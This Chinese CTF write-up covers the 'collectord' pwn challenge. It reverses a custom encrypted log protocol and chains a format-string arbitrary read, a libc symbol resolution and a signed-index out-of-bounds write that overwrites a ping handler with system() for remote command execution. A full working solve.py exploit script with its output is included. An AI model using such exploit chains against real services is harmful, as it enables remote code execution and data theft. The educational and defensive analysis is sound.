---
title: "长城杯网数智安全大赛2026 - collectord"
description: "逆向 LOG1 协议与流加密，隐藏 fmt 任意读泄漏 GOT 定位 system，edit 负 slot 越界写覆盖 handler[2] 取 flag。"
date: 2026-12-27
author: "AlbusPhos"
category: "Pwn"
subcategory: "Format String Read & Signedness OOB Write"
tags: ["pwn", "elf", "format-string", "arbitrary-read", "arbitrary-write", "signedness", "got-leak", "libc", "function-pointer-overwrite", "tls"]
difficulty: "Medium"
my_difficulty: "Hard"
event: "长城杯网数智安全大赛2026"
first_blood: false
cve: []
vuln_type: ["format-string", "signedness-validation-error", "out-of-bounds-write"]
technique: ["arbitrary-read", "got-leak", "libc-symbol-resolution", "function-pointer-overwrite", "command-injection"]
---

## Meta Info

### Challenge Statement

> 运维只留下了一个远程日志收集服务的客户端 `logc`，服务端 `collectord` 的二进制怎么也找不到了。
> 据说服务端上还留着几条客户端里没有实现的管理指令…… flag 在服务端的 `/home/ctf/flag`。
>
> - 附件：`logc`（x86-64 Linux，静态编译，无符号）
> - 服务地址见题目描述（TCP）。
> - 握手之后的所有报文都是加密的；`logc -v` 可以看到收发报文的明文。

服务入口经 TLS 转发；`./logc -h <HOST> -p <PORT> ping` 可先确认服务在线。

### Attachments

| Filename | Size | Type | SHA256 | Notes |
| --- | --- | --- | --- | --- |
| `logc` | 755752 B | ELF 64-bit LSB executable, x86-64, statically linked, stripped | `19cb039a758e4df9946ffff66860d15acba1e59999e9fc241a1c4b146345e4bf` | 题目附件；非 PIE，入口 `0x401b70`，`.text@0x4011c0`、`.rodata@0x489000`、`.bss@0x4b7ae0`，无符号表 |

解题脚本 `solve.py` 为本 writeup 编写，只依赖 Python 标准库（`socket` / `ssl` / `struct` / `zlib` 等），不是题目附件。

### Remote / Target

- TLS/TCP: `pwn-7f52339dca.ccb.xctf.org.cn:9999`（TLS 转发，客户端忽略自签名证书）
- 服务端 flag 路径：`/home/ctf/flag`
- 协议：`LOG1` v1，握手后全部报文流加密

### Environment

| Tool/Component | Version |
| --- | --- |
| OS | Kali GNU/Linux Rolling x86_64 |
| Python | 3.14.11 |
| file | 5.47 |
| GNU Binutils (`readelf`) | 2.47.50.20261212 |

### Flag

```
flag{t9MFYLbDRN4HiXNWyPsjYDpWgmeTO5rw}
```

---

## Summary

`collectord` 是远程日志收集服务，只给出静态编译客户端 `logc`。逆向恢复 `LOG1` 报文、握手密钥派生与按方向/seq 生成的流加密后，发现客户端 `.rodata` 的 XOR 混淆表还藏着 `fmt (0x08)` 与 `edit (0x0a)` 两个管理指令：`fmt` 的第 7 个可变参数可控，可构造任意地址逐字节读取，泄漏 `peer/ctx`、GOT 与 libc 基址并解析 `system`；`edit` 按有符号 `int16_t` 比较却只检查上界，负数 `slot` 可越界写 BSS 中的 `handler[2]`。把 `handler[2]` 改为 `system`，在握手时把 peer name 设为 `cat /home/ctf/flag`，再发送空 `ping` 即回显 flag。

<details>
<summary>Attack Chain Diagram</summary>

```mermaid
graph TD
    A["附件 logc: 静态 ELF64 / 非 PIE / stripped"] --> B["逆向 LOG1 头与 hello/welcome 握手: derive_key + stream_xor"]
    B --> C["XOR 0x5a 解码 .rodata 混淆表 -> 隐藏 fmt(0x08) / edit(0x0a)"]
    C --> D["fmt: 第 7 个可变参数可控 -> %p...%s 任意地址逐字节读"]
    D --> E["泄漏 peer_ptr (PIE+0x64e0) 与 GOT(write) (peer-0x5c0)"]
    E --> F["扫描 ELF / PT_DYNAMIC / GNU hash -> libc base + system"]
    F --> G["edit: int16_t slot 只查上界 31，负数越界写"]
    G --> H["slot=-2 offset=0xa2 覆盖 handler[2] = system"]
    H --> I["peer name = cat /home/ctf/flag, 空 ping 触发 system(ctx)"]
    I --> J["TLS 回显 flag"]
```

</details>

---

## Initial Recon

### Observed Information

```text
$ file logc
logc: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, BuildID[sha1]=0e1f778a99ab711bfd8f5051cb6cc5b9da5bed2e, for GNU/Linux 3.2.0, stripped
$ sha256sum logc
19cb039a758e4df9946ffff66860d15acba1e59999e9fc241a1c4b146345e4bf  logc
$ readelf -h logc
  Type: EXEC (Executable file)
  Entry point address: 0x401b70
```

- 附件 `logc` 大小 755752 B，静态链接、stripped、无符号表、非 PIE（`Type: EXEC`）。
- 题目提示服务端保留了几条客户端未实现的管理指令，flag 位于服务端 `/home/ctf/flag`。
- 握手之后所有报文都是加密的，但 `logc -v` 能看到收发报文明文——说明可以先还原协议与加密算法，再独立实现加密客户端。
- 静态分析发现 `.rodata` 中 `0x48f0a0` 处有一段 `0xad` 字节的 XOR 混淆表，运行时与 `0x5a` 异或解码，内容正是完整请求/响应/错误码表；其中 `fmt (0x08)` 与 `edit (0x0a)` 未在客户端 CLI 中暴露。
- 报文为 16 字节固定头 + 变长 payload，magic `LOG1`，带 CRC32 低 16 位；握手用双方 nonce 派生 64-bit 会话密钥，后续按 `seq`、方向和长度生成 XOR 流。

### Decision Reasoning

基于以上信息的方向判断：

- 只有客户端附件 → 必须先完整逆出 `LOG1` 报文格式、握手密钥派生与流加密，才能向远端构造任意加密请求。
- 题目明确提示“客户端未实现的管理指令” → 重点检查 `.rodata` 字符串/混淆表，而不是只跟踪 CLI 已实现的 `hello/ping/log/fetch/stats/bye/clear`。
- 解出隐藏指令后：`fmt` 禁用 `%n` 且第 7 个可变参数可控 → 天然是任意读；`edit` 把 `slot` 当有符号 `int16_t` 却只检查 `> 31` → 负数 `slot` 可越界写。两条组合成“泄漏地址 → 覆盖函数表”的利用链。
- 服务端二进制缺失且开启地址随机化 → 不能硬编码地址，必须先用 `fmt` 泄漏 `peer/ctx` 指针，再经 GOT 扫描 ELF、解析动态符号表定位 libc `system`。
- 最终目标：把 BSS 中 ping 对应的 `handler[2]` 覆盖为 `system`，将命令放在握手 peer name（≤63 字节），发送空 `ping` 即执行 `system(ctx)`。

---

## Workflow

### Step 1: 还原 `LOG1` 报文格式

`logc` 使用 16 字节固定头 + 变长 payload：

| 偏移 | 大小 | 字段 |
|---:|---:|---|
| 0 | 4 | magic = `"LOG1"` |
| 4 | 1 | version = `0x01` |
| 5 | 1 | type / opcode |
| 6 | 1 | encrypted flag（握手阶段为 0，之后为 1） |
| 7 | 1 | reserved = 0 |
| 8 | 4 | seq（u32 LE） |
| 12 | 2 | payload length（u16 LE，最大 `0x400`） |
| 14 | 2 | `CRC32(header[0:14] \|\| wire_payload) & 0xffff`（u16 LE） |
| 16 | len | payload（加密时此处为密文） |

> 校验顺序：先校验 magic/version/len，再用**线上密文**计算 CRC，最后按 `seq` 解密 payload。

### Step 2: 握手与密钥派生

客户端发送 `hello (0x01)`，明文、`enc=0`、`seq=0`：

```text
payload = [0x01][client_nonce u64 LE][name_len u8][name bytes]
```

服务端回复 `welcome (0x81)`：

```text
payload = [0x01][server_nonce u64 LE][banner_len u16 LE][banner bytes]
```

双方由两个 nonce 派生会话密钥：

```python
MASK = (1 << 64) - 1

def mix_no_final(x):
    x &= MASK
    x ^= x >> 30
    x = (x * 0xBF58476D1CE4E5B9) & MASK
    x ^= x >> 27
    x = (x * 0x94D049BB133111EB) & MASK
    return x

def derive_key(client_nonce, server_nonce):
    a = mix_no_final(client_nonce ^ 0x4C4F47434F4C4C45)
    b = mix_no_final(server_nonce ^ 0x43544F5231303337)
    s = (b ^ (b >> 31)) & MASK
    return ((s * 0x9E3779B97F4A7C15) ^ (a >> 31) ^ a) & MASK
```

握手完成后双方将 `enc` 置 1、发送序号归零，后续报文全部使用该密钥加密。

### Step 3: 流加密 `stream_xor`

加密本质上是按报文长度生成的 XOR 流，`direction=0` 为客户端到服务端，`direction=1` 为服务端到客户端：

```python
def stream_xor(data, key, seq, direction):
    if not data:
        return b""
    const = 0x7C3A1F5D0E9B8A64 if direction else 0x2F6E2B1A9D4C5B87
    z = (((seq & 0xFFFFFFFF) << 32) ^ (key ^ len(data)) ^ const) & MASK
    z ^= z >> 30
    z = (z * 0xBF58476D1CE4E5B9) & MASK
    z ^= z >> 27
    z = (z * 0x94D049BB133111EB) & MASK
    z ^= z >> 31

    out = bytearray(data)
    block = 0
    for i in range(len(out)):
        if (i & 7) == 0:
            z ^= z >> 12
            z = (z ^ ((z << 25) & MASK)) & MASK
            z ^= z >> 27
            block = (z * 0x2545F4914F6CDD1D) & MASK
        out[i] ^= (block >> ((i & 7) * 8)) & 0xFF
    return bytes(out)
```

> 三处细节不能搞错：CRC 覆盖的是**线上密文**而非明文；`stream_xor` 的方向常数不同，且每个 8 字节块更新一次 `block`。

### Step 4: 解码 XOR 混淆表，发现隐藏指令

客户端在 `0x48f0a0` 处有一段 `0xad` 字节的混淆表，运行时与 `0x5a` 异或解码：

```text
请求：01 hello, 02 ping, 03 log, 04 fetch, 05 stats, 06 bye,
      07 clear, 08 fmt, 0a edit
响应：81 welcome, 82 pong, 83 ack, 84 entry, 85 statr,
      86 byebye, 88 fmted, e0 err
错误：01 badhdr, 02 badlen, 03 crc, 04 seq, 05 ver,
      06 unknown, 07 range, 08 state, 09 badtpl
```

其中 `fmt (0x08)` 和 `edit (0x0a)` 未在客户端 CLI 中实现，是服务端管理指令。

### Step 5: `fmt` — 格式化字符串任意读

#### 请求与响应

```c
struct fmt_req {
    uint16_t slot;      // 0..31
    uint64_t value;     // 可控 u64
    uint8_t  tpl_len;   // <= 127
    char     tpl[tpl_len];
};
```

总长度必须严格等于 `11 + tpl_len`。成功响应 `0x88 fmted`：

```c
struct fmt_rsp {
    uint64_t value;     // 回显请求中的 value
    uint16_t out_len;
    char     out[out_len];
};
```

#### 格式串白名单

服务端允许：

- 格式标志：`-+ #0`
- 长度修饰：`h/l/L/q/j/z/t`
- 转换符：`d i o u x X c s p e f g G a A`

拒绝 `%n`、`%hn`、`%hhn`、`%ln`、位置参数 `%1$...`、`*`、孤立 `%` 及 NUL，返回 `badtpl (9)`。

#### 可变参数布局与任意读

服务端实际调用近似：

```c
__snprintf_chk(out, 0x3f6, 1, 0x3f6, tpl,
               peer_name_ptr,   // arg 1
               entry.level,     // arg 2
               entry.facility,  // arg 3
               entry.tag_ptr,   // arg 4
               entry.msg_ptr,   // arg 5
               entry.timestamp, // arg 6
               req.value);      // arg 7，完全可控
```

虽然禁用了位置参数，但用 6 个安全的 `%p` 消耗前 6 个参数后，紧接着的 `%s` 就会把第 7 个参数 `value` 当作指针解引用：

```text
%p%p%p%p%p%pZZZZ%s
```

用 `ZZZZ` 作为输出标记，`ZZZZ` 后的第一个字节就是目标地址的内容；若为空（读到 `0x00`）则输出里没有后续字节。由于服务端用结果字符串的长度发送回复，可以逐字节读取任意已映射内存，从而读取 ELF 头、程序头、动态段、GOT、libc 等。

### Step 6: `edit` — 负数 `slot` 越界写

#### 请求结构

```c
struct edit_req {
    int16_t  slot;       // 按有符号 16 位处理
    uint8_t  offset;     // 0..240
    uint8_t  len;        // data 长度
    uint8_t  data[len];
};
```

总长度必须为 `4 + len`。

服务端校验逻辑：

```c
if ((int16_t)slot > 31) return ERR_RANGE;
if (offset + len > 240) return ERR_RANGE;
```

`slot` 只检查了有符号上界 `> 31`，没有检查负数，因此所有负的 `int16_t` 都能通过。写入地址为：

```text
write_addr = peer_ctx_ptr + 0xee + slot * 0x100 + offset
```

其中 `peer_ctx_ptr`（服务端全局上下文，下文记作 `peer_ptr`）首字段为 64 字节 peer name；slot 步长为 `0x100`，data 区域在 slot 基址 `+0x0e`，大小为 240。槽位布局：

```text
slot base + 0x00 : uint64_t timestamp
slot base + 0x08 : uint8_t level, facility, tag_len, msg_len
slot base + 0x0c : padding[2]
slot base + 0x0e : char data[240]   // edit 的 offset 从这里开始
```

> `slot` 的校验用有符号比较却只设上界，导致负数 `slot` 把写入地址拉到 `ctx` 之前；`offset + len <= 240` 只约束槽内偏移，挡不住负数 `slot` 按 `0x100` 步长向低地址越界。

### Step 7: 泄漏 `peer/ctx` 指针、GOT → libc → `system`

`fmt` 的第一个可变参数就是 peer name 指针，也就是全局上下文 `ctx`：

```text
peer_ptr = int(fmt_request(slot=31, value=0, tpl=b"%p"), 16)
```

相对布局：

```text
peer_ptr = PIE + 0x64e0
dispatch table = peer_ptr - 0x80     // PIE + 0x6460
handler[2]     = peer_ptr - 0x70     // ping handler，位于可写 BSS
GOT(write)     = peer_ptr - 0x5c0    // PIE + 0x5f20
slot0.data     = peer_ptr + 0xee
```

通过 `peer_ptr - 0x5c0` 读取 GOT 中 `write` 的运行时地址，再向下逐页扫描 `\x7fELF` 找到 libc 基址。解析 libc 的 `PT_DYNAMIC`、`DT_SYMTAB`、`DT_STRTAB`、`DT_GNU_HASH`，按 GNU hash 查出 `system` 地址，并用 `write` 做解析自校验：

```text
[*] peer/context pointer: 0x55a3b5e4d4e0
[*] libc write GOT value: 0x7ff8f082d590
[*] libc base: 0x7ff8f0711000
[*] libc system: 0x7ff8f0769750
```

> 整个地址推导只依赖 `fmt` 的任意读原语：先用 `%p` 得到 `peer_ptr` 推出 PIE，再从 GOT 取 `write` 真实地址推出 libc，最后解析动态符号表得到 `system`，不需要服务端二进制或 libc 文件。

### Step 8: 覆盖 `handler[2]` 并触发命令回显

目标地址：

```text
target = peer_ptr - 0x70
data_base = peer_ptr + 0xee
delta = target - data_base = -0x15e
slot = -2, offset = 0xa2
```

`offset + len = 0xa2 + 8 = 0xaa <= 0xf0`，满足全部校验。写入 `system` 地址后，服务端分发表中的 ping 处理函数即变为 libc `system`。

握手的 peer name 设为：

```text
cat /home/ctf/flag
```

长度不超过 63 字节。发送空 payload 的 `ping (0x02)` 后，服务端按 `handler[type](ctx, &req)` 调用 `handler[2]`，等价于：

```c
system(ctx);   // ctx 首字段即 "cat /home/ctf/flag"
```

服务端处理连接时已将客户端 socket 接到子进程标准输入输出，因此 `cat` 的输出直接通过 TLS 连接返回：

```text
[*] edit slot=-2 offset=0xa2 -> handler[2]=0x55a3b5e4d470
[*] raw output: b'flag{t9MFYLbDRN4HiXNWyPsjYDpWgmeTO5rw}\n'
flag{t9MFYLbDRN4HiXNWyPsjYDpWgmeTO5rw}
```

---

### Complete Solution

完整脚本 `solve.py` 只依赖 Python 标准库，通过 TLS 与远端交互：

```bash
python3 solve.py pwn-7f52339dca.ccb.xctf.org.cn -p 9999 -v
```

#### solve.py

```python
#!/usr/bin/env python3
"""collectord exploit: recover the LOG1 session key, abuse hidden fmt/edit commands,
overwrite the ping handler with libc system(), and execute a shell command as the peer name."""

import argparse
import os
import re
import socket
import ssl
import struct
import sys
import time
import zlib

MASK = (1 << 64) - 1
MAGIC = b"LOG1"
FMT_READ_TEMPLATE = b"%p%p%p%p%p%pZZZZ%s"


def log(msg, verbose):
    if verbose:
        print(f"[*] {msg}", file=sys.stderr)


def gnu_hash(name: bytes) -> int:
    h = 5381
    for byte in name:
        h = ((h * 33) + byte) & 0xFFFFFFFF
    return h


def derive_key(client_nonce: int, server_nonce: int) -> int:
    def mix_no_final(value: int) -> int:
        value &= MASK
        value ^= value >> 30
        value = (value * 0xBF58476D1CE4E5B9) & MASK
        value ^= value >> 27
        value = (value * 0x94D049BB133111EB) & MASK
        return value

    a = mix_no_final((client_nonce ^ 0x4C4F47434F4C4C45) & MASK)
    b = mix_no_final((server_nonce ^ 0x43544F5231303337) & MASK)
    s = (b ^ (b >> 31)) & MASK
    r = (s * 0x9E3779B97F4A7C15) & MASK
    return (r ^ (a >> 31) ^ a) & MASK


def stream_xor(data: bytes, key: int, seq: int, direction: int) -> bytes:
    if not data:
        return b""
    const = 0x7C3A1F5D0E9B8A64 if direction else 0x2F6E2B1A9D4C5B87
    z = (((seq & 0xFFFFFFFF) << 32) ^ (key ^ len(data)) ^ const) & MASK
    z ^= z >> 30
    z = (z * 0xBF58476D1CE4E5B9) & MASK
    z ^= z >> 27
    z = (z * 0x94D049BB133111EB) & MASK
    z ^= z >> 31

    out = bytearray(data)
    block = 0
    for i in range(len(out)):
        if (i & 7) == 0:
            z ^= z >> 12
            z = (z ^ ((z << 25) & MASK)) & MASK
            z ^= z >> 27
            block = (z * 0x2545F4914F6CDD1D) & MASK
        out[i] ^= (block >> ((i & 7) * 8)) & 0xFF
    return bytes(out)


def build_packet(ptype: int, payload: bytes, seq: int, encrypted: bool, key: int) -> bytes:
    body = stream_xor(payload, key, seq, 0) if encrypted else payload
    hdr14 = struct.pack(
        "<4sBBBBIH",
        MAGIC,
        1,
        ptype,
        1 if encrypted else 0,
        0,
        seq & 0xFFFFFFFF,
        len(payload),
    )
    crc = zlib.crc32(hdr14 + body) & 0xFFFF
    return hdr14 + struct.pack("<H", crc) + body


class Collector:
    def __init__(self, host: str, port: int, name: bytes, verbose: bool = False):
        self.host = host
        self.port = port
        self.name = name
        self.verbose = verbose
        self.sock = None
        self.key = 0
        self.encrypted = False
        self.seq = 0

    def connect(self):
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        raw = socket.create_connection((self.host, self.port), timeout=10)
        self.sock = ctx.wrap_socket(raw, server_hostname=self.host)
        self.sock.settimeout(10)

    def close(self):
        if self.sock is not None:
            try:
                self.sock.close()
            except OSError:
                pass

    def _recvall(self, n: int) -> bytes:
        buf = bytearray()
        while len(buf) < n:
            chunk = self.sock.recv(n - len(buf))
            if not chunk:
                raise EOFError("connection closed")
            buf += chunk
        return bytes(buf)

    def send_packet(self, ptype: int, payload: bytes = b""):
        packet = build_packet(ptype, payload, self.seq, self.encrypted, self.key)
        self.sock.sendall(packet)
        self.seq = (self.seq + 1) & 0xFFFFFFFF

    def recv_packet(self):
        header = self._recvall(16)
        magic, version, ptype, encrypted, _reserved, seq, plen = struct.unpack(
            "<4sBBBBIH", header[:14]
        )
        if magic != MAGIC or version != 1:
            raise ValueError("bad reply header")
        crc_header = struct.unpack_from("<H", header, 14)[0]
        payload = self._recvall(plen) if plen else b""
        crc = zlib.crc32(header[:14] + payload) & 0xFFFF
        if crc != crc_header:
            raise ValueError("bad reply crc")
        if encrypted:
            payload = stream_xor(payload, self.key, seq, 1)
        return ptype, payload, seq, encrypted

    def hello(self):
        if not (0 < len(self.name) <= 63):
            raise ValueError("peer name must be 1..63 bytes")
        client_nonce = int.from_bytes(os.urandom(8), "little")
        payload = struct.pack("<BQB", 1, client_nonce, len(self.name)) + self.name
        self.encrypted = False
        self.seq = 0
        self.send_packet(1, payload)
        ptype, plain, _seq, encrypted = self.recv_packet()
        if ptype != 0x81 or encrypted or len(plain) < 11 or plain[0] != 1:
            raise ValueError("bad welcome")
        server_nonce = struct.unpack_from("<Q", plain, 1)[0]
        banner_len = struct.unpack_from("<H", plain, 9)[0]
        banner = plain[11 : 11 + banner_len]
        self.key = derive_key(client_nonce, server_nonce)
        self.encrypted = True
        self.seq = 0
        log(f"welcome: {banner!r}", self.verbose)
        return banner

    def fmt_request(self, slot: int, value: int, template: bytes) -> bytes:
        if len(template) > 127:
            raise ValueError("fmt template too long")
        payload = struct.pack("<HQB", slot, value, len(template)) + template
        self.send_packet(0x08, payload)
        ptype, plain, _seq, _encrypted = self.recv_packet()
        if ptype == 0xE0:
            code = struct.unpack_from("<H", plain, 0)[0]
            raise RuntimeError(f"fmt error {code}")
        if ptype != 0x88 or len(plain) < 10:
            raise RuntimeError(f"unexpected fmt reply type={ptype:#x}")
        out_len = struct.unpack_from("<H", plain, 8)[0]
        return plain[10 : 10 + out_len]

    def leak_peer_ptr(self) -> int:
        out = self.fmt_request(31, 0, b"%p")
        return int(out, 16)

    def read_many(self, addrs, batch: int = 128) -> bytes:
        addrs = list(addrs)
        result = bytearray()
        for start in range(0, len(addrs), batch):
            chunk = addrs[start : start + batch]
            for addr in chunk:
                payload = struct.pack("<HQB", 31, addr, len(FMT_READ_TEMPLATE)) + FMT_READ_TEMPLATE
                self.send_packet(0x08, payload)
            for _addr in chunk:
                ptype, plain, _seq, _encrypted = self.recv_packet()
                if ptype == 0xE0:
                    code = struct.unpack_from("<H", plain, 0)[0]
                    raise RuntimeError(f"fmt read error {code}")
                if ptype != 0x88 or len(plain) < 10:
                    raise RuntimeError(f"unexpected fmt read reply type={ptype:#x}")
                out_len = struct.unpack_from("<H", plain, 8)[0]
                out = plain[10 : 10 + out_len]
                marker = out.find(b"ZZZZ")
                data = out[marker + 4 :] if marker >= 0 else b""
                result.append(data[0] if data else 0)
        return bytes(result)

    def read_bytes(self, addr: int, n: int, batch: int = 128) -> bytes:
        return self.read_many(range(addr, addr + n), batch=batch)

    def edit(self, slot_u16: int, offset: int, data: bytes):
        payload = struct.pack("<HBB", slot_u16 & 0xFFFF, offset, len(data)) + data
        self.send_packet(0x0A, payload)
        ptype, plain, _seq, _encrypted = self.recv_packet()
        if ptype == 0xE0:
            code = struct.unpack_from("<H", plain, 0)[0]
            raise RuntimeError(f"edit error {code}")
        if ptype != 0x83 or len(plain) < 6:
            raise RuntimeError(f"unexpected edit reply type={ptype:#x}")
        return plain

    def find_elf_base(self, hint_addr: int, max_pages: int = 0x400) -> int:
        start_page = hint_addr & ~0xFFF
        pages_per_batch = 16
        for batch_start in range(0, max_pages, pages_per_batch):
            pages = [
                start_page - i * 0x1000
                for i in range(batch_start, min(batch_start + pages_per_batch, max_pages))
            ]
            addrs = []
            for page in pages:
                addrs.extend((page, page + 1, page + 2, page + 3))
            data = self.read_many(addrs)
            for i, page in enumerate(pages):
                if data[i * 4 : i * 4 + 4] == b"\x7fELF":
                    return page
        raise RuntimeError("ELF base not found")

    def resolve_symbol(self, elf_base: int, name: bytes) -> int:
        ehdr = self.read_bytes(elf_base, 64)
        if ehdr[:4] != b"\x7fELF":
            raise ValueError("not an ELF")
        e_phoff = struct.unpack_from("<Q", ehdr, 32)[0]
        e_phentsize = struct.unpack_from("<H", ehdr, 54)[0]
        e_phnum = struct.unpack_from("<H", ehdr, 56)[0]
        phdrs = self.read_bytes(elf_base + e_phoff, e_phnum * e_phentsize)
        dyn_vaddr = dyn_memsz = None
        for i in range(e_phnum):
            p_type, _p_flags, _p_offset, p_vaddr, _p_paddr, _p_filesz, p_memsz, _p_align = (
                struct.unpack_from("<IIQQQQQQ", phdrs, i * e_phentsize)
            )
            if p_type == 2:
                dyn_vaddr, dyn_memsz = p_vaddr, p_memsz
                break
        if dyn_vaddr is None:
            raise RuntimeError("PT_DYNAMIC not found")

        dynamic = self.read_bytes(elf_base + dyn_vaddr, dyn_memsz)
        tags = {}
        for i in range(0, len(dynamic) - 15, 16):
            tag, value = struct.unpack_from("<QQ", dynamic, i)
            if tag == 0:
                break
            tags[tag] = value

        strtab = tags[5]
        symtab = tags[6]
        syment = tags.get(11, 24)
        gnu_hash_addr = tags.get(0x6FFFFEF5)
        if not gnu_hash_addr:
            raise RuntimeError("DT_GNU_HASH not found")

        target_hash = gnu_hash(name)
        nbuckets, symoffset, bloom_size, _bloom_shift = struct.unpack(
            "<IIII", self.read_bytes(gnu_hash_addr, 16)
        )
        buckets_addr = gnu_hash_addr + 16 + bloom_size * 8
        bucket = struct.unpack(
            "<I", self.read_bytes(buckets_addr + (target_hash % nbuckets) * 4, 4)
        )[0]
        if bucket == 0:
            raise RuntimeError(f"symbol {name!r} not found")
        chains_addr = buckets_addr + nbuckets * 4
        index = bucket
        while True:
            chain = struct.unpack(
                "<I", self.read_bytes(chains_addr + (index - symoffset) * 4, 4)
            )[0]
            if (chain & ~1) == (target_hash & ~1):
                sym = self.read_bytes(symtab + index * syment, syment)
                st_name = struct.unpack_from("<I", sym, 0)[0]
                st_value = struct.unpack_from("<Q", sym, 8)[0]
                candidate = self.read_bytes(strtab + st_name, len(name) + 1)
                if candidate == name + b"\x00":
                    return elf_base + st_value
            if chain & 1:
                break
            index += 1
        raise RuntimeError(f"symbol {name!r} not found")

    def send_trigger_and_read(self, ptype: int, timeout: float = 8.0) -> bytes:
        self.send_packet(ptype, b"")
        self.sock.settimeout(2.0)
        data = bytearray()
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                chunk = self.sock.recv(4096)
            except (socket.timeout, ssl.SSLError, OSError):
                break
            if not chunk:
                break
            data += chunk
            if re.search(rb"flag\{[^}\r\n]+\}", data):
                break
        return bytes(data)


def exploit(host: str, port: int, command: str, verbose: bool = False) -> str:
    name = command.encode()
    client = Collector(host, port, name, verbose=verbose)
    client.connect()
    try:
        client.hello()
        peer_ptr = client.leak_peer_ptr()
        log(f"peer/context pointer: {peer_ptr:#x}", verbose)
        if client.read_bytes(peer_ptr, len(name)) != name:
            raise RuntimeError("peer name verification failed")

        got_write = struct.unpack("<Q", client.read_bytes(peer_ptr - 0x5C0, 8))[0]
        log(f"libc write GOT value: {got_write:#x}", verbose)
        libc_base = client.find_elf_base(got_write)
        log(f"libc base: {libc_base:#x}", verbose)
        system_addr = client.resolve_symbol(libc_base, b"system")
        log(f"libc system: {system_addr:#x}", verbose)
        if client.resolve_symbol(libc_base, b"write") != got_write:
            raise RuntimeError("libc symbol resolution self-check failed")

        # handler[type] table lives at peer_ptr - 0x80; ping is handler[2] at peer_ptr - 0x70.
        # edit writes at peer_ptr + 0xee + slot*0x100 + offset, with slot checked as signed int16.
        target = peer_ptr - 0x70
        data_base = peer_ptr + 0xEE
        delta = target - data_base
        slot = delta // 0x100
        offset = delta - slot * 0x100
        if not (slot < 0 and 0 <= offset <= 0xF0 and offset + 8 <= 0xF0):
            raise RuntimeError("failed to encode edit target")
        log(f"edit slot={slot} offset={offset:#x} -> handler[2]={target:#x}", verbose)
        client.edit(slot & 0xFFFF, offset, struct.pack("<Q", system_addr))

        raw = client.send_trigger_and_read(0x02)
        log(f"raw output: {raw!r}", verbose)
        match = re.search(rb"flag\{[^}\r\n]+\}", raw)
        if not match:
            raise RuntimeError(f"flag not found in output: {raw!r}")
        return match.group(0).decode()
    finally:
        client.close()


def main(argv=None):
    parser = argparse.ArgumentParser(description="collectord exploit")
    parser.add_argument(
        "host",
        nargs="?",
        default=os.environ.get("COLLECTORD_HOST", "pwn-7f52339dca.ccb.xctf.org.cn"),
        help="collectord TLS host",
    )
    parser.add_argument(
        "-p",
        "--port",
        type=int,
        default=int(os.environ.get("COLLECTORD_PORT", "9999")),
        help="collectord TLS port (default 9999)",
    )
    parser.add_argument(
        "--cmd",
        default="cat /home/ctf/flag",
        help="shell command sent as the peer name (max 63 bytes)",
    )
    parser.add_argument("-v", "--verbose", action="store_true")
    args = parser.parse_args(argv)
    try:
        flag = exploit(args.host, args.port, args.cmd, args.verbose)
    except Exception as exc:
        print(f"solve failed: {exc}", file=sys.stderr)
        return 1
    print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```

#### Execution Result

```text
$ python3 solve.py pwn-7f52339dca.ccb.xctf.org.cn -p 9999 -v
[*] welcome: b'collectord v1.0 - 32 slots, drop your logs here'
[*] peer/context pointer: 0x55a3b5e4d4e0
[*] libc write GOT value: 0x7ff8f082d590
[*] libc base: 0x7ff8f0711000
[*] libc system: 0x7ff8f0769750
[*] edit slot=-2 offset=0xa2 -> handler[2]=0x55a3b5e4d470
[*] raw output: b'flag{t9MFYLbDRN4HiXNWyPsjYDpWgmeTO5rw}\n'
flag{t9MFYLbDRN4HiXNWyPsjYDpWgmeTO5rw}
```

---

## Reflection

本题真正的入口不是常规的输入溢出，而是“客户端逆向 + 隐藏管理指令 + 两个参数校验缺陷”的组合：

1. **从客户端反推服务端协议**：只有 `logc` 时，必须完整还原 `LOG1` 头、hello/welcome 握手、`derive_key` 与方向相关的 `stream_xor`，否则无法发送任何加密管理请求。CRC 覆盖线上密文、握手后 seq 归零、收发方向常数不同，是三个容易写错的细节。
2. **隐藏指令藏在 XOR 混淆表里**：题目提示“客户端未实现的管理指令”，`0x48f0a0` 处 `0xad` 字节与 `0x5a` 异或后直接给出 `fmt (0x08)`、`edit (0x0a)` 及全部错误码；只跟进 CLI 分支会错过真正的攻击面。
3. **白名单不等于安全**：`fmt` 禁用 `%n` 与位置参数，但第 7 个可变参数仍可控，用 6 个 `%p` 消耗前 6 个参数后接 `%s` 就能解引用任意地址；配合 `ZZZZ` 标记和服务端按结果长度返回，形成逐字节任意读。
4. **有符号比较的经典坑**：`edit` 将 `slot` 按 `int16_t` 与 `31` 比较，只挡住了上界，负数全部通过；地址 `peer_ptr + 0xee + slot * 0x100 + offset` 中以 `0x100` 为步长向低地址越界，`slot=-2, offset=0xa2` 恰落到 BSS 的 `handler[2]`。
5. **用读原语实现动态链接器**：服务端二进制和 libc 都不可得，脚本通过 `fmt` 读 GOT、向下扫 `\x7fELF` 定位 libc，再解析 `PT_DYNAMIC`、`DT_SYMTAB`、`DT_STRTAB`、`DT_GNU_HASH` 查找 `system`，并用 `write` 回查做自校验，完全绕开 ASLR 与缺少符号文件的问题。
6. **从任意写到命令执行**：覆盖 `handler[2]` 为 `system` 后，把命令放在握手 peer name（`ctx` 首字段，≤63 字节），发送空 `ping` 触发 `handler[2](ctx, &req)` 等价于 `system(ctx)`，服务端把子进程输出接回 TLS socket，直接回显 flag。

防御上应做到：`slot` 校验同时包含 `slot >= 0`，边界与偏移相加前做宽度/溢出检查；格式化输出使用固定模板而非用户提供的 `tpl`；不要保留未使用的高权限管理指令，函数分发表不应位于可写 BSS；同时开启 PIE/RELRO/Canary 等常规缓解只能提高门槛，无法替代正确的输入校验。
